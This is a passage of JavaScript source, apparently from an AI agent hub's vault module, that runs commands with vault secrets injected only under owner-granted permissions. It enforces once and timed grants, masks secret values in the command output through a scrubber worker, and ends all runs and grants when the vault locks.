        verdict = VR.runVerdict({ state: vaultState(), plan: spec, shape, entries: again, granted, remembered: { until: null }, seen: true, instance: instanceKind(), policy: 'allow', passes: [...passes(), ...answered], now: now() });
        if (verdict.ok) verdict = { ok: true, by: asked === 'always' ? (a.window ? 'window' : 'always') : 'once' };   // r7: the run the «Allow for 1 hour» press let through
      }
      if (!verdict.ok) { if (verdict.code === 'vault_locked') { try { vault.blocked(VB.actorOf(caller.name), VB.wait('vault-run')); } catch { } } note(verdict.code, { ...head, askId }); return verdict; }
      // THE SCAN OFF THE LOOP (主开发 r1573; the read's BLOCKER): the run's scrubber worker starts HERE, before the caller, the caps
      // and the once-grant are asked — so no await sits between the cap check below and runs.add, and a refusal after it spends no
      // grant. It starts without the values: spawnRun hands them over, once, right before the child spawns. One that cannot start
      // refuses the run by name; a lock while it started (the epoch moved) refuses it as the lock
      // the starts are counted with the runs (taken in the same tick as this check): a burst of calls never starts more workers than
      // the caps let run — each start is let go after its await, whatever came of it, and the caps below are asked again
      const sconv = caller.conversationId;
      if ((startingBy.get(sconv) || 0) + callerRuns(sconv) >= RUNS_PER_CALLER || startingAll + runs.size + holds.size >= RUNS_MAX) { giveBackLate(); return named('too_many_runs'); }
      startingBy.set(sconv, (startingBy.get(sconv) || 0) + 1); startingAll++;
      let scrub;
      try { scrub = await startScrub(); } finally { const n = (startingBy.get(sconv) || 1) - 1; if (n > 0) startingBy.set(sconv, n); else startingBy.delete(sconv); startingAll--; }
      if (scrub.refused) { giveBackLate(); if (signal && signal.aborted) { note('caller_gone', head); return named('caller_gone'); } if (lockGen !== lg0 || vaultState() !== 'unlocked') { try { vault.blocked(VB.actorOf(caller.name), VB.wait('vault-run')); } catch { } note('vault_locked', head); return named('vault_locked'); } note('spawn_failed', { ...head, why: `the scrubber (${scrub.refused})` }); return named('spawn_failed', { why: 'the scrubber could not start' }); }   // the caller gone first (the read's #22)
      scrubOfRun = scrub;   // r1919 (5): a started worker only (a refused start is no scrubber: its worker already ended)
      const unscrub = (r) => { scrub.close(); return r; };
      if (lockGen !== lg0 || vaultState() !== 'unlocked') { try { vault.blocked(VB.actorOf(caller.name), VB.wait('vault-run')); } catch { } note('vault_locked', head); return unscrub(named('vault_locked')); }
      if (signal && signal.aborted) { giveBackLate(); note('caller_gone', head); return unscrub(named('caller_gone')); }
      const undone = unjudged(); if (undone) { note(undone.code, head); return unscrub(undone); }
      if (callerRuns(caller.conversationId) >= RUNS_PER_CALLER || runs.size + holds.size >= RUNS_MAX) { giveBackLate(); return unscrub(named('too_many_runs')); }
      // A ONCE-GRANT IS SPENT BEFORE THE RUN (a grant never runs twice): still the very row the verdict read — a lock, the switch
      // or another run of this conversation took it meanwhile ⇒ nothing runs
      for (const a of admitted) {
        if (grants.get(a.pair) !== a.g || !(a.g.until > now())) { note('use_not_granted', head); return unscrub(named('use_not_granted')); }
        if (a.g.once) spent.push(a);
      }
      for (const a of spent) { grants.delete(a.pair); a.g.spent = true; a.g.spentAt = now(); noteEnded(a.g, 'used', a.g.spentAt); inFlight.add(a.g); }   // r1700 (1): the spend is written as its end «used» AT the spend, by the one writer of use ends — a restart while its run runs says the earlier truth (a burned run takes it back: restoreOnce)
      while (inFlight.size > ENDED_MAX) inFlight.delete(inFlight.values().next().value);
      // L3 (int331) + round 14: a once-grant is spent only when a child RAN — restore it when nothing ran (entry_unknown / too-short
      // / spawn_failed), but NEVER across a lock (the epoch moved, or the vault is no longer unlocked): a lock ends every grant
      // (vault_locked is not in BURNED; onLocked cleared them), so restoreOnce must not bring a spent once-grant back after one.
      const BURNED = new Set(['use_not_granted', 'owner_unread', 'owner_not_shown', 'entry_not_runnable', 'entry_unknown', 'entry_too_short_to_mask', 'spawn_failed', 'run_path_unsafe', 'git_not_on_seal', 'tool_not_sealed',
        'file_missing', 'file_damaged', 'file_unreadable', 'file_moved', 'caller_gone', 'file_needs_file', 'file_too_large_for_a_run']);   // lane lg-vault-file cure (round 2): a sealed file that could not be read, or a caller gone while its file was read — nothing ran: the once-grant comes back
      // round 3 (the cure's second read, BLOCKER): `caller_gone` is burned only when NOTHING RAN — a child that ran and was stopped
      // because its caller left answers it `killed` (as a lock's does), and its once-grant ENDS as used: an agent that kills its own
      // CLI after the work never gets the owner's «Allow once» back for 8 hours. A spent grant that a LOCK ended before its child
      // could run (the file read, the build) ends `lock`, not `used` (nothing used it).
      const restoreOnce = (r) => { const burned = r && r.ok === false && BURNED.has(r.code) && !r.killed; if (burned) for (const a of spent) { a.g.spent = false; delete a.g.spentAt; } for (const a of spent) inFlight.delete(a.g); if (burned) for (const a of spent) unsayUse(a.g);   // nothing ran: not spent. It comes back only when nothing ENDED it meanwhile: the owner's OFF of an entry it holds (an OFF landing between the spend and here — the asynchronous spawn error's road) ends it «revoked» at the OFF, as each grant the OFF ended (r901); a lock ends it «lock» at the lock — it was out of `grants` when onLocked ended the live ones and cleared every end timer — as each grant the lock ended; the FIRST of the two is its end (the first end stands; its For-you record and `uses` say so)
      const open = burned && lockGen === lg0 && vaultState() === 'unlocked', lockT = lockGen !== lg0 ? lockedAt : now();
      if (!burned) for (const a of spent) { if (r && r.ok === false && r.code === 'vault_locked' && !r.killed && !r.ran) grantEnded(a.g, 'lock', lockT); else grantEnded(a.g, 'used'); } else for (const a of spent) { const offT = offTimeOf(a.g), pe = a.g.pendingEnd; if (offT && (open || offT <= lockT)) grantEnded(a.g, 'revoked', offT); else if (pe && (open || pe.at <= lockT)) grantEnded(a.g, pe.by, pe.at); else if (!open) grantEnded(a.g, 'lock', lockT); else if (a.g.until > now()) { if (!a.g.endedBy) grants.set(a.pair, a.g); } }   // the cure's round 3: a lock that ended the run before its child ran (the file's read) ends the grant `lock`, never `used`
      if (open) giveBackLate(); return r; };   // wake-approve-card r6 (int361 over vault-agent-own's lock epoch): a once-grant that RAN ends on its record («allowed once · ended HH:MM»); a burned one is restored (never across a lock)   // round 23: a BURNED refusal after the spend gives the late pass back too (nothing ran)
      if (sealedTool && toolFd != null && !toolSealed(spec.tool, toolFd)) { note('tool_not_sealed', { ...head, tool: toolName, why: 'ownership changed between the hash and the spawn' }); return restoreOnce(unscrub(named('tool_not_sealed', { tool: toolName, words: "the tool's ownership changed between the hub's check and the run — a root-owned program became writable before it could start, so it was not run; nothing ran" }))); }   // round 15: tool_changed's one remaining case — a sealed tool whose fstat ownership moved before the exec; round 16 (MINOR): a refusal AFTER the spend restores the once-grant (nothing ran), and the words say THIS path's cause
      fdHandedOff = true;
      const out = spawnRun({ caller, spec, sharedIds, shape, head, verdict, askId, place, base, signal, t0, note, receipt: runReceipt, toolFd, closeTool, toolName, scrub, lg0, unjudged, onRan: () => { for (const a of spent) a.g.ran = true; } });   // (r1825) a child STARTED: the once-grants it spent RAN
      const nextOf = (r) => (r && r.ok && recipe && (verdict.by === 'once' || verdict.by === 'late') ? { ...r, next: recipe.words } : r);   // lane vault-standing-request: a run the owner let through ONCE says the standing road
      return out && typeof out.then === 'function' ? out.finally(() => scrub.close()).then(restoreOnce).then(nextOf) : nextOf(restoreOnce(unscrub(out)));   // THE SCAN OFF THE LOOP: the worker never outlives the run — every road out of spawnRun ends it (a no-op after its end)
    } finally {
      if (!fdHandedOff) closeTool();   // round 14: an early return before the hand-off releases the open tool fd
      if (!fdHandedOff && scrubOfRun) scrubOfRun.close();   // r1919 (5): no road out of run() that never reached the spawn leaves its worker alive (a no-op after its end)
    }
  }

  async function spawnRun({ caller, spec, sharedIds = new Set(), head, verdict, askId, place, base, signal, t0, note, receipt, toolFd, closeTool, toolName, scrub, unjudged, onRan = null, lg0 = lockGen }) {
    // round 11: the sealed env is built HERE, at the spawn. The PATH is the set of root-owned realpaths computed ONCE at boot; if a
    // runSeal tool has no safe system dir to run from (a root hub, or git only under a writable prefix) the run is refused BY NAME.
    // round 14 (MAJOR): the SEAL's host comes ONLY from gh's ROUTING inputs — -R/--repo, --hostname, GH_HOST, a spec positional's
    // host (shape.routeHosts) — never a URL in a body / title / template / env value (those are the CARD's words, shape.hosts; r13
    // read head.hosts and so followed a link in an issue BODY to that host). The host the command ROUTED to (the verdict approved
    // it) wins over the mint's --for, BOTH directions: a value minted --for a GHES host used against github.com homes to GH_TOKEN +
    // GH_HOST=github.com, and a github-minted value used against a named GHES host homes to GH_ENTERPRISE_TOKEN + that host.
    const sealHost = (() => {
      if (!spec.row || !spec.row.runSeal || !spec.row.runSeal.hostEnv) return null;
      const route = [...new Set((head.routeHosts || []).filter(Boolean))];
      if (route.length === 1) return route[0];
      if (route.length > 1) return null;   // more than one routing host named: no single pin
      const mint = [...new Set(spec.refs.map((r) => { const rw = rowOf(r); const pv = (rw && rw.provenance) || {}; return pv.prov === 'minted' ? VR.forHostOf(pv.forHost) : null; }).filter(Boolean))];
      return mint.length === 1 ? mint[0] : null;
    })();
    const sealEnv = sealEnvFor(spec.row, base, sealHost);
    if (spec.row && spec.row.runSeal && !sealEnv.PATH) { closeTool(); note('run_path_unsafe', { ...head }); return named('run_path_unsafe'); }
    // round 14 (MINOR, the r11 "git not found ⇒ re-check"): gh spawns `git` as a child; if git is not on the sealed (root-owned)
    // PATH the run would silently fail — gitOnSeal is resolved ONCE at boot over the same sealed PATH; refuse BY NAME here.
    // round 13/14: the tool was opened, SEALED-checked and hashed in run() (the digest FIRST). spawnRun exec's the SAME inode via
    // /proc/<pid>/fd (toolFd, held from the hash), or by path where /proc is absent (a sealed root-owned inode is unswappable). The
    // held fd is closed in finish() with the run.
    // THE VALUES — read now, held in this closure only for the spawn and the scrubbers; never stored, never logged
    let values = new Map();
    const kept = new Set();   // row B-0b6d: the refs read as a USER NAME — decided ONCE, at the value's read (a turn after it counts from the next run)
    const hold = { conv: caller.conversationId };   // the U1a cure: this run's slot, held across the awaits below (the caps count it)
    holds.add(hold);
    // the cure (the acceptance read): a file's bytes are zeroed on EVERY early return, not only at the run's end — and the slot is given back
    const dropValues = () => { holds.delete(hold); if (values) for (const x of values.values()) if (Buffer.isBuffer(x)) x.fill(0); values = null; };
    for (const r of spec.refs) {
      let v = null;
      try { v = fileFactsOf(r) ? await fileBytesRaced(r, signal) : valueOf(r); } catch (e) {
        const c0 = String((e && e.code) || 'unreadable'), c = /vault_locked/.test(c0) ? 'vault_locked' : c0;
        dropValues(); closeTool();
        if (c === 'vault_locked') { try { vault.blocked(VB.actorOf(caller.name), VB.wait('vault-run')); } catch { } }   // round 3: a lock the read met names the run, as every other lock refusal of the door does
        // the cure: a sealed file that cannot be opened (or a lock while it was read) is said by its OWN name, with its door
        if (STATUS[c]) { note(c, { ...head, ref: r.ref }); return named(c, { ref: r.ref }); }
        note('entry_unknown', { ...head, ref: r.ref, why: c.slice(0, 60) }); return named('entry_unknown', { ref: r.ref });
      }
      if (v == null) { dropValues(); note('entry_unknown', { ...head, ref: r.ref }); closeTool(); return named('entry_unknown', { ref: r.ref }); }
      // row B-c902: …and is what was just read still the caller's? A card may have waited since the verdict, and the old id, opened again, stored a value of its own under the same name (asked AFTER the read: a value sealed anew carries its new time)
      if (VR.agentScopeOf(r) && !sharedIds.has(r.id)) { const w = rowOf(r) ? whoseOf(caller, [r])(r) : 'gone'; if (w !== 'own') { const c = w === 'gone' ? 'entry_unknown' : notOwnCode(w); if (Buffer.isBuffer(v)) v.fill(0); dropValues(); note(c, { ...head, ref: r.ref }); closeTool(); return named(c, { ref: r.ref }); } }
      // row B-0b6d: a user name has no floor (the floor is masking's)
      if (!Buffer.isBuffer(v) && keptOf(r)) kept.add(r.ref);
      if (!kept.has(r.ref) && (Buffer.isBuffer(v) ? v.length : Buffer.byteLength(v, 'utf8')) < VR.MIN_MASK_BYTES) { if (Buffer.isBuffer(v)) v.fill(0); dropValues(); note('entry_too_short_to_mask', { ...head, ref: r.ref }); closeTool(); return named('entry_too_short_to_mask', { ref: r.ref }); }
      values.set(r.ref, v);
    }
    // lane lg-vault-file (B-0830, 主开发 r4378): a FILE is VALUES of the ONE scrubber. Its bytes ride the run's values to the run's
    // scan worker (scrub.give, once, below) and the WORKER spells its pieces (src/vault-file.js runValuesOf: the whole ≤ 2 KiB, its
    // base64 / hex in 64-character pieces, every line of ≥ 16 B, a long line's pieces, the trimmed whole ≤ 4 KiB; PEM armor out) —
    // never a masker of its own (the cure's index and stepper are gone: one scrubber cannot disagree with itself), never on the loop.
    // A lock (its epoch moved) or the caller gone while the file was read stops it HERE: nothing spawns, never spawn-then-stop.
    const stopIf = () => { if (lockGen !== lg0 || vaultState() !== 'unlocked') throw Object.assign(new Error('locked'), { code: 'vault_locked' }); if (signal && signal.aborted) throw Object.assign(new Error('gone'), { code: 'caller_gone' }); const u = unjudged(); if (u) throw Object.assign(new Error('unjudged'), { code: u.code, answer: u }); };
    const stopped = (e) => { dropValues(); closeTool(); if (e.code === 'vault_locked') { try { vault.blocked(VB.actorOf(caller.name), VB.wait('vault-run')); } catch { } } note(e.code, { ...head }); return e.answer || named(e.code); };
    try { stopIf(); } catch (e) { return stopped(e); }
    // 主开发 r4625 (1): THE CHECKS ASKED AGAIN AFTER THE READ — an entry re-put under the same name while the run waited (its scan
    // worker, a card, the read) can turn a text reference into a file, or a file past the figure; refused by the same names, nothing
    // materialized (both codes are BURNED: nothing ran, a once-grant comes back)
    const late = fileMisuseOf(spec, (r) => Buffer.isBuffer(values.get(r.ref)));
    if (late) { dropValues(); closeTool(); note('file_needs_file', { ...head, ref: late }); return named('file_needs_file', misuseAnswerOf(late)); }
    const lateLarge = fileTooLargeOf(spec, (r) => Buffer.isBuffer(values.get(r.ref)), (r) => values.get(r.ref).length);
    if (lateLarge) { dropValues(); closeTool(); note('file_too_large_for_a_run', { ...head, ref: lateLarge.ref }); return named('file_too_large_for_a_run', tooLargeAnswerOf(lateLarge)); }
    const secrets = spec.refs.filter((r) => !kept.has(r.ref)).map((r) => { const v = values.get(r.ref); return Buffer.isBuffer(v) ? { ref: r, file: v } : { ref: r, value: v }; });   // row B-0b6d: a user name is never in the masker's list (its value still reaches the child: `values`)
    // lane lg-vault-file: a FILE lands as `f<slot>-<its name>` (a tool that wants its extension gets it), its slot's other files as before
    const fileNames = new Map(spec.files.filter((f) => f.template == null && Buffer.isBuffer(values.get(f.ref))).map((f) => { const r = spec.refs.find((y) => y.ref === f.ref); const ff = r && fileFactsOf(r); return [f.slot, VF.diskNameOf(ff ? ff.name : 'file')]; }));   // the shell-safe spelling of its name (adversarial read r1)
    // ONE scrubber per run, both pipes in arrival order (one window) — IN ITS OWN WORKER (主开发 r1505 / r1573: THE SCAN OFF THE
    // LOOP), started in run() before the caps; it gets the run's values HERE, once, BEFORE any file holds a value (the review: a
    // throw here leaked the folder), and builds its masker before it reads the first piece (a build that throws there is a lost
    // worker: the output withheld by name)
    scrub.give(secrets);
    holds.delete(hold);   // from here to runs.add(rec) nothing awaits: the run takes its slot back as its record
    let dir = null;
    try {
      dir = fs.mkdtempSync(path.join(runRoot(), RUN_DIR_PREFIX)); fs.chmodSync(dir, 0o700);
      const ofd = fs.openSync(path.join(dir, OWNER_FILE), fs.constants.O_WRONLY | fs.constants.O_CREAT | fs.constants.O_EXCL | (fs.constants.O_NOFOLLOW || 0), 0o600);
      try { const mb = Buffer.from(JSON.stringify(hubIdentity || { pid: process.pid })), wrote = fs.writeSync(ofd, mb); if (wrote !== mb.length) throw Object.assign(new Error(`the owner mark was written short (${wrote} of ${mb.length} bytes)`), { code: 'ESHORTMARK' }); } finally { fs.closeSync(ofd); }   // r1213 (b): a SHORT write is a failed mark — the run stops before any value file and its folder is shredded, as a thrown write is
    } catch (e) { if (dir) shredDir(dir); scrub.close(); dropValues(); note('spawn_failed', { ...head, why: `the run directory (${e.code || e.message})` }); closeTool(); return named('spawn_failed', { why: 'the run directory could not be made' }); }
    const mark = path.basename(dir);
    const m = VR.materialize(spec, { valueOf: (ref) => values.get(ref), pathOf: (slot) => path.join(dir, fileNames.has(slot) ? `f${slot}-${fileNames.get(slot)}` : `f${slot}`) });
    try {
      for (const f of m.files) {
        const fd = fs.openSync(f.path, fs.constants.O_WRONLY | fs.constants.O_CREAT | fs.constants.O_EXCL | (fs.constants.O_NOFOLLOW || 0), 0o600);
        try { fs.writeSync(fd, f.content); } finally { fs.closeSync(fd); }
      }
    } catch (e) { shredDir(dir); scrub.close(); dropValues(); note('spawn_failed', { ...head, why: `a run file (${e.code || e.message})` }); closeTool(); return named('spawn_failed', { why: 'a run file could not be written' }); }
    return new Promise((resolve) => {
      const rec = { conv: caller.conversationId, name: caller.name || null, child: null, stopped: null, hard: null, timer: null, dir, mark, piped: false, closeScrub: () => scrub.close() };   // closeScrub: the lock ends the worker of a run that waits for its end (r1919 (1))
      const dec = { out: new StringDecoder('utf8'), err: new StringDecoder('utf8') };
      const parts = { out: [], err: [] };
      const handOn = (o) => { parts.out.push(o.out); parts.err.push(o.err); };   // what the run's scrubber hands on, each to the stream it came on
      scrub.onOut = handOn;   // its worker's replies, in the order the reads were posted
      let got = 0, truncated = false, done = false, spawnError = null;
      const gotBy = { out: 0, err: 0 };   // B-c2e9 (主开发 r8862): the bytes read of each stream — where a cut came, said in the answer
      const take = (k, buf) => {
        if (truncated || done) return;   // the read's #20: a read after the end is no piece
        let b = buf;
        if (got + b.length > VR.OUTPUT_MAX_BYTES) { b = b.subarray(0, VR.OUTPUT_MAX_BYTES - got); truncated = true; }
        got += b.length; gotBy[k] += b.length;
        const text = dec[k].write(b);
        if (text) scrub.push(k, text);   // posted to the run's worker; its answer comes back through onOut
      };
      const finish = (code, sig) => {
        if (done) return;
        done = true; rec.done = true;   // THE SCAN OFF THE LOOP (the read's #6): stop() is a no-op from here — the run's end is decided NOW, its line written when the worker answers
        if (rec.offAbort) rec.offAbort();
        closeTool();   // round 13: the open tool fd (held from the hash through the exec) is released with the run
        // r1919 (1): the run STAYS in `runs` until its worker has answered its end — the caps count a worker that still holds values,
        // and a lock in that wait finds the run: it ends the worker (the output withheld by name) and the run answers the lock's line
        try { timers.clear(rec.timer); } catch { }
        try { timers.clear(rec.hard); } catch { }
        // THE RUN ENDS WHOLE: its group's leftovers (a backgrounded `cmd &`) and every process still carrying its mark (setsid,
        // a double fork) hold the value in their environ — they end with it (the review: they outlived a lock)
        killGroup(rec, 'SIGKILL');
        // ROW B-6bb9: the look for the mark is its own process's now, so its answer is waited for (at most to its bound), and the run's
        // answer behind it. The values wait for neither: they go in this turn, only the door's mark stays until that answer
        const over = endLeft(rec);
        // round 21 («never drop a byte»): a CUT stream (the 2 MiB bound, a timeout, a lock, the caller gone) FLUSHES its held tail
        // SCRUBBED — scrub.end(cut) masks every complete value in it and masks the one trailing partial-value prefix a cut can leave
        // (was: the tail dropped for good, so bytes vanished; a naive raw flush leaked the half value — the masker now does both)
        const cut = truncated || !!rec.stopped || rec.piped;   // + the pipes cut 2 s after the child's exit (the review)
        // B-c2e9 (主开发 r8862): THE ANSWER IS WHOLE OR SAYS WHERE IT WAS CUT — the pipes cut by the grace (a process the command left
        // behind held them) are said (`pipesCut`), and that cut and the 2 MiB bound name their place: the bytes read of each stream
        const pipesCut = !!rec.piped, cutAt = truncated || pipesCut ? { out: gotBy.out, err: gotBy.err } : null;   // {out, err}: never a field named stdout / stderr beside the scrubbed text (test-vault-law)
        const stoppedAt = rec.stopped, spawnErr = spawnError;   // the read's #6: what ended the run is what it was at its end, not when the worker answers
        for (const k of ['out', 'err']) scrub.push(k, dec[k].end());
        Promise.all([scrub.end(cut), over]).then(([e, { n: strays, unread: straysUnread, refused: straysRefused }]) => {   // THE SCAN OFF THE LOOP: the line and the answer wait for the worker's end (or its loss: withheld by name)
          runs.delete(rec);   // r1919 (1): gone from the caps and the lock's walk only now, its worker ended
          handOn(e);
          lastScrub = { ...scrub.stats };
          dropValues();
          const ms = now() - t0;
          const c = e.counts, stoppedBy = rec.lockedInEnd ? 'lock' : stoppedAt;   // r1919 (1): a lock that landed while the worker answered the end gives the lock's line
          // round 21 (fb-93219e801a): the run's output scrubber is VALUE-based ONLY — createRunMasker (`scrub`) above masked the
          // injected values and their encodings; the NAME-based secret-shapes rules (R2/R5/R6/R7/R8) do NOT run over a child's own
          // output — a JSON field named `key`/`auth`/`token` the tool returns is the tool's data, not a secret (unless its VALUE is
          // an injected value, which createRunMasker already caught), and the name-based bare-value rule SWALLOWS a one-line JSON
          // (the owner's agent got 1008 bytes of «redacted» for a 10 KB response). The name-based belt is for text whose values are
          // UNKNOWN (chat, logs, the group feed, the judge input), never a run's output. See kb-design-lessons, the vault-run row (THE TWO SCRUBBERS).
          const outT = { text: parts.out.join(''), redacted: 0 }, errT = { text: parts.err.join(''), redacted: 0 };
          const scrubbed = { hits: c.hits, bytes: c.bytes, byForm: Object.fromEntries(VR.FORMS.map((f) => [f, c.byForm[f] || 0]).filter(([, n]) => n)), ...(e.lost ? { withheld: 'scrub_worker_gone' } : c.over ? { withheld: 'scrub_work_bound' } : {}) };   // the later fact first: a worker lost after its masker met the bound (the read's #10)   // 主开发 r1216: the owner's record says a run whose scrubbing met its work bound (the output after the words withheld) — ONE field, on the audit line and the answer
          // the run's RECEIPT (minted at the run's start): the agent's answer, its audit line and each entry's use line carry the same one (design D1: a use + a receipt)
          const line = { ...head, receipt, allowedBy: verdict.by, askId, exit: Number.isInteger(code) ? code : null, signal: sig || null, ms, timedOut: stoppedBy === 'timeout', truncated, ...(pipesCut ? { pipesCut: true } : {}), ...(cutAt ? { cutAt } : {}), tailDropped: false, strays, ...(straysUnread ? { straysUnread } : {}), ...(straysRefused ? { straysRefused } : {}), scrubbed, redacted: outT.redacted + errT.redacted, stdout: utf8Head(outT.text), stderr: utf8Head(errT.text) };
          if (spawnErr) { const { receipt: _r, ...noRun } = line; note('spawn_failed', { ...noRun, why: spawnErr }); resolve(named('spawn_failed', { why: spawnErr })); return; }   // no child ran: no receipt, no use
          if (stoppedBy === 'lock') { const ranFirst = stoppedAt !== 'lock'; note('vault_locked', { ...line, killed: !ranFirst, ...(ranFirst ? { ran: true } : {}) }); try { vault.blocked(VB.actorOf(caller.name), VB.wait('vault-run')); } catch { } resolve(ranFirst ? { ...named('vault_locked', { killed: false, ran: true, receipt }), words: LOCKED_AFTER_RAN[stoppedAt === 'timeout' || stoppedAt === 'gone' ? stoppedAt : 'end'] } : named('vault_locked', { killed: true })); return; }   // r2161 (c): a child that FINISHED before the lock — its words (and the CLI) say the command RAN
          if (stoppedBy === 'gone') { note('caller_gone', { ...line, killed: true }); resolve(named('caller_gone', { killed: true })); return; }   // the cure's round 3: a child RAN — `killed`, so restoreOnce ends its once-grant as used (caller_gone is BURNED only when nothing ran)
          note('ran', line);
          resolve({ ok: true, exit: line.exit, signal: line.signal, timedOut: line.timedOut, truncated, ...(pipesCut ? { pipesCut: true } : {}), ...(cutAt ? { cutAt } : {}), ...(straysUnread ? { leftUnread: true } : {}), ms, stdout: outT.text, stderr: errT.text, scrubbed: { hits: scrubbed.hits, bytes: scrubbed.bytes, ...(scrubbed.withheld ? { withheld: scrubbed.withheld } : {}) }, redacted: line.redacted, by: verdict.by, shapeId: head.shapeId, receipt });
        }).catch((x) => {   // the read's #9: never a run whose answer hangs
          runs.delete(rec); dropValues();
          try { log(`vault-run: the run's answer could not be written (${(x && x.message) || x})`); } catch { }
          // r1919 (2): a child that RAN answers its own code, outside BURNED (a spent once-grant never comes back), its use line
          // written (a receipt on the note); a child that never spawned stays spawn_failed (nothing ran: the grant is given back)
          if (spawnErr) { try { note('spawn_failed', { ...head, why: spawnErr }); } catch { } resolve(named('spawn_failed', { why: spawnErr })); return; }
          try { note('run_unanswered', { ...head, receipt, why: 'the answer could not be written' }); } catch { }
          resolve(named('run_unanswered', { receipt }));
        });
      };
      let child;
      try {
        // round 12 (MINOR): home the credential to the run's host — the agent passed it as a GH_TOKEN reference (runSeal.credRef);
        // the DOOR sets the env NAME gh honours for the pinned host (GH_TOKEN for github.com / *.ghe.com, GH_ENTERPRISE_TOKEN for a
        // GHES host) and clears the other, so a value minted --for a GHES host reaches gh and the agent names neither name.
        const credHome = (() => { const rs = spec.row && spec.row.runSeal; if (!rs || !rs.credRef || !sealHost) return {}; const ref = rs.credRef, name = VR.ghCredEnvFor(sealHost, spec.row), val = m.env[ref]; return (name && name !== ref && val !== undefined) ? { [name]: val, [ref]: undefined } : {}; })();
        const execPath = toolFd != null ? ('/proc/' + process.pid + '/fd/' + toolFd) : spec.tool;   // round 13: exec the open inode we hashed, never a second path lookup
        const argv0 = toolFd != null ? spec.tool : m.argv[0];   // the child's argv[0] = the tool's real path (gh reads it only for help text)
        // B-7f18 (B-460d's follow-up): WHAT AN AGENT STARTS NEVER OUTRANKS THE HUB — the start's step (src/server/spawn-priority.js:
        // 5 while agents.lowerCpuPriority is on) is read BEFORE the spawn and set on the run's child the moment spawn returns (its exec
        // has then succeeded; lowerRun). NOT `nice` in front, as a conversation's line has: nice would be one more program holding the
        // minted env with none of this door's ownership checks, it cannot keep the argv[0] the agent typed (a multi-call program
        // dispatches on it), and a failed exec would come back as a run that ran. Its cost, said: what the tool starts before the set
        // reaches it keeps the hub's priority. A refused set (a security module) leaves the run as it is
        let by = 0; try { const pri = spawnPriority(), b = pri && pri.priority && pri.priority.by; by = Number.isInteger(b) && b >= 1 && b <= 19 ? b : 0; } catch { by = 0; }
        child = spawnImpl(execPath, m.argv.slice(1), { argv0, cwd: place, env: { ...base, ...m.env, ...sealEnv, ...credHome, [MARK_ENV]: mark }, stdio: [m.stdin != null ? 'pipe' : 'ignore', 'pipe', 'pipe'], detached: true, windowsHide: true });
        if (by && child && child.pid) { try { lowerImpl(child.pid, by); } catch { } }
      } catch (e) { spawnError = String((e && e.code) || (e && e.message) || 'spawn').slice(0, 80); finish(null, null); return; }
      if (child && child.pid && typeof onRan === 'function') { try { onRan(); } catch { } }   // (r1825) a child with a pid STARTED — from the spend to here nothing awaits, so a delete or a new approval lands after this word: a child with no pid is a burn on its way (its spawn error)
      rec.child = child;
      rec.since = child && child.pid ? Number(PI.starttimeOf(child.pid, procOpts)) || 0 : 0;   // row B-6bb9: nothing older than the run's child can carry its mark
      runs.add(rec);
      if (verdict.window && child.pid) sayWindowUse(verdict.window, receipt, caller.conversationId || caller.sessionKey || null);   // r7: a run the 1-hour window let through — ONE notice, nothing filed
      child.on('error', (e) => { const why = String((e && e.code) || (e && e.message) || 'spawn').slice(0, 80); if (!child.pid) { spawnError = why; finish(null, null); } else { try { log(`vault-run: the child's error after its spawn (${why}) — it ran; its end is the run's answer`); } catch { } } });   // 主开发 r2229: the journal call inside a listener never throws out of it   // r2161 (a): the spawn-failed word (which gives a spent once-grant back) only when no pid was ever given
      if (child.stdout) child.stdout.on('data', (b) => take('out', b));
      if (child.stderr) child.stderr.on('data', (b) => take('err', b));
      if (m.stdin != null && child.stdin) { child.stdin.on('error', () => { }); child.stdin.end(m.stdin); }
      child.on('close', (code, sig) => finish(code, sig));
      // a grandchild that left the group and holds the pipes open never holds the answer: PIPE_GRACE_MS after the child's exit, the pipes are cut
      child.on('exit', (code, sig) => { const t = timers.set(() => { if (done) return; rec.piped = true; try { child.stdout && child.stdout.destroy(); child.stderr && child.stderr.destroy(); } catch { } finish(code, sig); }, pipeGraceMs); t?.unref?.(); });
      rec.timer = timers.set(() => stop(rec, 'timeout'), spec.timeoutSec * 1000);
      rec.timer?.unref?.();
      if (signal && typeof signal.addEventListener === 'function') { if (signal.aborted) stop(rec, 'gone'); else { const onAbort = () => stop(rec, 'gone'); signal.addEventListener('abort', onAbort, { once: true }); rec.offAbort = () => signal.removeEventListener('abort', onAbort); } }   // THE SCAN OFF THE LOOP (the read's #6): removed at finish
    });
  }

  // THE LOCK (decision ③): every running child ends BY NAME, every card settles, the seen shapes and the 8-hour «always» go
  function onLocked(why = 'lock') {
    for (const rec of [...runs]) {
      if (rec.done) { rec.lockedInEnd = true; log(`the vault locked (${why}): ending the scrubber of the run of ${rec.conv || '?'}, which waited for its end`); rec.closeScrub(); continue; }   // r1919 (1): its child already ended; its worker still held the values
      log(`the vault locked (${why}): stopping the run of ${rec.conv || '?'}`); stop(rec, 'lock'); shredDir(rec.dir, { keepMark: true });   // its files go AT ONCE (the child is being stopped); the door's mark at its end, once its leftovers were looked for (endLeft)
    }
    for (const q of [...asks.values()]) settle(q, 'vault_locked', 'locked');
    asking.batch = true;   // B-4934: one recount after the whole withdrawal, not one per request
    try { for (const q of [...requests.values()]) if (!q.saving) settleRequest(q, 'vault_locked', 'locked'); } finally { asking.batch = false; }   // lane vault-manual-and-lock: every open request is withdrawn
    askingLine();
    lockGen++; lockedAt = now();   // (B-a14b follow: a burned run the lock crossed is dated at the lock's own instant) round 14: the lock epoch moves — restoreOnce never brings a spent once-grant back across it
    for (const lq of [...lateAsks.values()]) removeLate(lq, 'vault_locked', 'vault');   // lane vault-agent-own r20b: an open late card settles vault_locked, its pass ends
    lateOnce.clear(); lateByShape.clear();
    for (const g of grants.values()) grantEnded(g, 'lock');   // r6: each grant's record says it ended («allowed for 8 hours · ended HH:MM»)
    for (const g of shortAlways.values()) grantEnded(g, 'lock');   // … and each 8-hour «always» (memory: a lock ends it)
    for (const h of endTimers.values()) { try { timers.clear(h); } catch { } }
    endTimers.clear();
    seen.clear(); shortAlways.clear(); grants.clear(); hostPasses.clear(); db = null; dbEpoch = -1;   // … and every grant ends (once / 8 hours) — and every host pass (lane vault-agent-own)
  }
  if (typeof vault.onLock === 'function') vault.onLock((why) => onLocked(why));
  // r6: A RESTART ENDS EVERY GRANT (the grant rows are memory; the vault locks at each start) — a record that still reads live
  // (its `until` ahead, no end written: the hub stopped inside its 8 hours) says so now
  // B-44f3: judged at the READ — while For you is held unread its list is empty because it is unread (no record would be seen,
  // and noteFact is refused): the grant cards would read «granted until …» after the read
